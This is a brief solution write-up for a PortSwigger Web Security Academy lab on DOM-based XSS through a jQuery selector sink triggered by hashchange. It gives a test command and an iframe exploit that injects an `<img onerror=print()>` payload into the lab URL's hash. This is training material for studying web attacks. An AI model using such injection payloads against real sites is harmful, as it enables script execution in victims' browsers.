# DOM XSS in jQuery selector sink using a hashchange event

https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-selector-hash-change-event

## Exploit

1. `python -m lib.xss.fire <lab-url> --source hashchange --js 'print()'` confirms the `<img src=1 onerror=print()>` hash payload fires `print()`.
2. On the exploit server, set the body to the iframe below and Deliver to victim:
   `<iframe src="https://<lab-id>.web-security-academy.net/#" onload="this.src+='<img src=x onerror=print()>'"></iframe>`
